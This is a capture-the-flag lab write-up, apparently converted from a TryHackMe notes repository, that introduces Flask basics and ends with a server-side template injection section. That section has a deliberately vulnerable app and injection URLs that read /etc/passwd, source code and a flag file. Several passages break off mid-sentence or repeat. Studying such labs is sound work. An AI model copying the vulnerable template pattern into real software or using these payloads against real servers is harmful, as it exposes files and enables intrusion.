# Introduction to Flask

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F8749CE9E36D3045`
> Repository: jesusgavancho/TryHackMe_and_HackTheBox
> Original path: Introduction to Flask.md
> Source: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Introduction%20to%20Flask.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `lfi`
**Platform:** Unknown
**Difficulty:** 

## Description

This room continues my python-frameworks series. Learning Python can be extremely useful for penetration testers, and a simple understanding of its frameworks can be a key to success. In this room (lesson), we are going to learn about one of the easiest and fastest ones. Flask is a micro web framework written in Python. It is classified as a microframework because it does not require particular tools or libraries. It has no database abstraction layer, form validation, or any other components where pre-existing third-party libraries provide common functions. However, Flask supports extensions that can add application features as if they were implemented in Flask itself. Extensions exist for o

## Concept

This room continues my python-frameworks series. Learning Python can be extremely useful for penetration testers, and a simple understanding of its frameworks can be a key to success. In this room (lesson), we are going to learn about one of the easiest and fastest ones. Flask is a micro web framework written in Python. It is classified as a microframework because it does not require particular tools or libraries. It has no database abstraction layer, form validation, or any other components where pre-existing third-party libraries provide common functions. However, Flask supports extensions that can add application features as if they were implemented in Flask itself. Extensions exist for o

## Objective

Reproduce the documented solution for Introduction to Flask and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Installation and Deployment basics
- Basic syntax and routing
- HTTP Methods and Template Rendering
- File Upload

## Tools

curl, python, file

## Phases

### analysis: Installation and Deployment basics

Let's proceed with basic installation. For this room, we are going to use Python3. You can get it for both Windows and Linux here: Link Now open up a terminal/cmd and install Flask by running: pip3 install Flask After a couple of seconds, you'll get everything you need for using Flask. Make a separate directory for your demo project and start a virtual environment there. Virtual environments are independent groups of Python libraries, one for each project. Packages installed for one project will

Documented artifact:
┌──(witty㉿kali)-[~]
└─$ pip3 install Flask
Defaulting to user installation because normal site-packages is not writeable
Requirement already satisfied: Flask in /usr/lib/python3/dist-packages (2.0.3)
                                                                                   
┌──(witty㉿kali)-[~]
└─$ ls
bug_hunter  Documents  Music     Public     Videos
Desktop     Downloads  Pictures  Templates
                                                                                   
┌──(witty㉿kali)-[~]
└─$ mkdir Programacion  
                                                                                   
┌──(witty㉿kali)-[~]
└─$ cd Programacion 

┌──(witty㉿kali)-[~/Programacion]
└─$ export FLASK_APP=hello.py
                                                                                   
┌──(witty㉿kali)-[~/Programacion]
└─$ ls
                                                                                   
┌──(witty㉿kali)-[~/Programacion]
└─$ flask run

### analysis: Basic syntax and routing

Let's start with the basic 'Hello World' app: As you can see, we first imported the Flask library (line 1), then defined a variable app to be a flask project. Then we assign a function hello_world to the / root address of the web page. So the application should display 'Hello, TryHackMe!' on the deployed website. Check if that's the case! You might have noticed that on line 4 we were using an app.route method. In Flask this allows us to create different pages and dynamic URLs. Simply make a few

```text
┌──(witty㉿kali)-[~/Programacion]
└─$ cat hello.py   
from flask import Flask
app = Flask(__name__)

@app.route('/')
def hello_world():
	return 'Hello, TryHackMe!'

┌──(witty㉿kali)-[~/Programacion]
└─$ export FLASK_APP=hello.py
                                                                                   
┌──(witty㉿kali)-[~/Programacion]
└─$ flask run                
 * Serving Flask app 'hello.py' (lazy loading)
 * Environment: production
   WARNING: This is a development server. Do not use it in a production deployment.
   Use a production WSGI server instead.
 * Debug mode: off
WARNING: This is a development server. Do not use it in a production deployment. Use a production WSGI server instead.
 * Running on http://127.0.0.1:5000
Press CTRL+C to quit

┌──(witty㉿kali)-[~/Programacion]
└─$ flask run --port=1337
 * Serving Flask app 'hello.py' (lazy loading)
 * Environment: production
   WARNING: This is a development server. Do not use it in a production deployment.
   Use a production WSGI server instead.
 * Debug mode: off
WARNING: This is a development server. Do not use it in a production deployment. Use a production WSGI server instead.
 * Running on http://127.0.0.1:1337
Press CTRL+C to quit
127.0.0.1 - - [17/Feb/2023 11:32:00] "GET / HTTP/1.1" 200 -
127.0.0.1 - - [17/Feb/2023 11:32:00] "GET /favicon.ico HTTP/1.1" 404 -

Hello, TryHackMe!

┌──(witty㉿kali)-[~/Programacion]
└─$ cat hello.py
from flask import Flask
app = Flask(__name__)

@app.route('/')
def hello_world():
	return 'Hello, TryHackMe!'

@app.route('/admin')
def admin():
	return 'Hello Admin :)'

http://127.0.0.1:1337/admin
```

### analysis: HTTP Methods and Template Rendering

As you might already know, web applications use different HTTP methods when accessing URLs. Those usually are GET and POST. By default, a route (see task 3) only answers to GET requests. BUT, you can easily use the methods argument in the route() to handle different HTTP methods. Take a look at line 9. Here we are separating HTTP methods into GET and POST in order to instruct Flask on how to handle them. Inside the function, we can make python differently respond to an incoming GET or POST reque

```text
┌──(witty㉿kali)-[~/Programacion]
└─$ cat request.py 
from flask import request
from flask import Flask
app = Flask(__name__)

def do_the_login():
	return 'This was a POST request'

def show_the_login_form():
	return 'Not POST. Are you GETting me? :)'

@app.route('/login', methods=['GET', 'POST'])
def login():
	if request.method == 'POST':
		return do_the_login()
	else:
		return show_the_login_form()

┌──(witty㉿kali)-[~/Programacion]
└─$ export FLASK_APP=request.py
                                                    
┌──(witty㉿kali)-[~/Programacion]
└─$ flask run --port=1337      
 * Serving Flask app 'request.py' (lazy loading)
 * Environment: production
   WARNING: This is a development server. Do not use it in a production deployment.
   Use a production WSGI server instead.
 * Debug mode: off
WARNING: This is a development server. Do not use it in a production deployment. Use a production WSGI server instead.
 * Running on http://127.0.0.1:1337
Press CTRL+C to quit
127.0.0.1 - - [17/Feb/2023 11:51:07] "GET / HTTP/1.1" 404 -
127.0.0.1 - - [17/Feb/2023 11:51:11] "GET /login HTTP/1.1" 200 -
127.0.0.1 - - [17/Feb/2023 11:52:05] "GET /login HTTP/1.1" 200 -

┌──(witty㉿kali)-[~/Programacion]
└─$ curl -X POST http://127.0.0.1:1337/login                                                                  
This was a POST request 

┌──(witty㉿kali)-[~/Programacion]
└─$ cat render.py 
from flask import render_template
from flask import Flask
app = Flask(__name__)

@app.route('/rendered')
def hello(name=None):
	return render_template('template.html', name=name)

https://www.digitalocean.com/community/tutorials/how-to-use-templates-in-a-flask-application

┌──(witty㉿kali)-[~/Programacion]
└─$ mkdir templates    

┌──(witty㉿kali)-[~/Programacion/templates]
└─$ nano template.html 
                                                                                                
┌──(witty㉿kali)-[~/Programacion/templates]
└─$ cat template.html 

    
    Hello from Flask

    Hello again, TryHackMe!

┌──(witty㉿kali)-[~/Programacion]
└─$ export FLASK_APP=render.py
                                                    
┌──(witty㉿kali)-[~/Programacion]
└─$ flask run --port=1337     
 * Serving Flask app 'render.py' (lazy loading)
 * Environment: production
   WARNING: This is a development server. Do not use it in a production deployment.
   Use a production WSGI server instead.
 * Debug mode: off
WARNING: This is a development server. Do not use it in a production deployment. Use a production WSGI server instead.
 * Running on http://127.0.0.1:1337
Press CTRL+C to quit
127.0.0.1 - - [17/Feb/2023 12:14:20] "GET /rendered HTTP/1.1" 200 -

view-source:http://127.0.0.1:1337/rendered

    
    Hello from Flask

    Hello again, TryHackMe!
```

**Expected:** show_the_login_form() one.

### exploitation: File Upload

Flask also makes it easy for us to handle uploaded files. You can access those files by looking at the files attribute on the request object. Each uploaded file is stored in that dictionary. It behaves just like a standard Python file object, but it also has a save() method that allows you to store that file on the filesystem of the server. [Source: Flask documentation] It is important to understand that you'll need a small HTML page with an upload form for this to work. (Example) This is the wa

```text
┌──(witty㉿kali)-[~/Programacion]
└─$ cat fileupload.py 
from flask import request
from werkzeug.utils import secure_filename
from flask import render_template
from flask import Flask
app = Flask(__name__)

@app.route('/upload', methods=['GET', 'POST'])
def upload_file():
    if request.method == 'POST':
        f = request.files['filename']
        f.save('uploads/' + secure_filename(f.filename))
    return render_template('upload.html')

┌──(witty㉿kali)-[~/Programacion/templates]
└─$ cat upload.html  

Click on the "Choose File" button to upload a file:

  
  

┌──(witty㉿kali)-[~/Programacion]
└─$ mkdir uploads

┌──(witty㉿kali)-[~/Programacion]
└─$ export FLASK_APP=fileupload.py
                                                                             
┌──(witty㉿kali)-[~/Programacion]
└─$ flask run --port=1337         
 * Serving Flask app 'fileupload.py' (lazy loading)
 * Environment: production
   WARNING: This is a development server. Do not use it in a production deployment.
   Use a production WSGI server instead.
 * Debug mode: off
WARNING: This is a development server. Do not use it in a production deployment. Use a production WSGI server instead.
 * Running on http://127.0.0.1:1337
Press CTRL+C to quit
127.0.0.1 - - [17/Feb/2023 13:05:14] "POST /upload HTTP/1.1" 200 -
127.0.0.1 - - [17/Feb/2023 13:05:18] "POST /upload HTTP/1.1" 200 -

Now go to http://127.0.0.1:1337/upload

and upload something and will save in upload directory :)

In my case I'm uploading hello.py

┌──(witty㉿kali)-[~/Programacion/uploads]
└─$ cat hello.py   
from flask import Flask
app = Flask(__name__)

@app.route('/')
def hello_world():
	return 'Hello, TryHackMe!'

@app.route('/admin')
def admin():
	return 'Hello Admin :)'

Was really fun!
```

### exploitation: Flask Injection

Start Machine At this point, it looks like Flask is a great framework for young developers. It definitely is a great tool but a simple misconfiguration may lead to severe security consequences. A major vulnerability was found in Flask's template rendering. The template engine provided within the Flask framework may allow developers to introduce Server-Side Template Injection (SSTI) vulnerabilities. An attacker can execute code within the context of the server. In some cases, it may lead to a ful

```python
Testing

┌──(witty㉿kali)-[~/Programacion]
└─$ cat vulnerable.py 
from flask import Flask, request, render_template_string, render_template

app = Flask(__name__)

@app.route('/vuln')
def hello_ssti():
	person = {'name':"HackerTHM", 'password':"123456789"}
	if request.args.get('name'):
		person['name'] = request.args.get('name')
	
	template = '''Hello %s!''' % person['name'] # Problem
	
	return render_template_string(template, person=person)

def get_user_file(f_name):
	with open(f_name) as f:
		return f.readlines()

app.jinja_env.globals['get_user_file'] = get_user_file

if __name__ == "__main__":
	app.run(debug=True)

┌──(witty㉿kali)-[~/Programacion]
└─$ export FLASK_APP=vulnerable.py 
                                                                 
┌──(witty㉿kali)-[~/Programacion]
└─$ flask run --port=1337         
 * Serving Flask app 'vulnerable.py' (lazy loading)
 * Environment: production
   WARNING: This is a development server. Do not use it in a production deployment.
   Use a production WSGI server instead.
 * Debug mode: off
WARNING: This is a development server. Do not use it in a production deployment. Use a production WSGI server instead.
 * Running on http://127.0.0.1:1337
Press CTRL+C to quit
127.0.0.1 - - [17/Feb/2023 13:20:37] "GET / HTTP/1.1" 404 -
127.0.0.1 - - [17/Feb/2023 13:20:46] "GET /vuln HTTP/1.1" 200 -

http://127.0.0.1:1337/vuln?name={{%20person.password%20}}

Hello 123456789!

http://127.0.0.1:1337/vuln?name={{%20get_user_file(%22/etc/passwd%22)%20}}

Hello ['root:x:0:0:root:/root:/usr/bin/zsh\n', 'daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\n'
....

http://127.0.0.1:1337/vuln?name={{%20get_user_file(%22/home/witty/Programacion/vulnerable.py%22)%20}}

Hello ['from flask import Flask, request, render_template_string, render_template\n', '\n', 'app = Flask(__name__)\n', '\n', "@app.route('/vuln')\n", 'def hello_ssti():\n', '\tperson = {\'name\':"HackerTHM", \'password\':"123456789"}\n', "\tif request.args.get('name'):\n", "\t\tperson['name'] = request.args.get('name')\n", '\t\n', "\ttemplate = '''Hello %s!''' % person['name'] # Problem\n", '\t\n', '\treturn render_template_string(template, person=person)\n', '\n', 'def get_user_file(f_name):\n', '\twith open(f_name) as f:\n', '\t\treturn f.readlines()\n', '\n', "app.jinja_env.globals['get_user_file'] = get_user_file\n", '\n', 'if __name__ == "__main__":\n', '\tapp.run(debug=True)\n']!

http://{target_ip}:5000/vuln?name={{%20get_user_file(%22/home/flask/flag.txt%22)%20}}

Hello ['<REDACTED_FLAG>\n']!
```

**Expected:** output the password.

## Source

- Repository: `jesusgavancho/TryHackMe_and_HackTheBox`
- Path: `Introduction to Flask.md`
- Commit: `79a1966038832fba66dd39cfa0d8a08622530192`
- URL: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Introduction%20to%20Flask.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
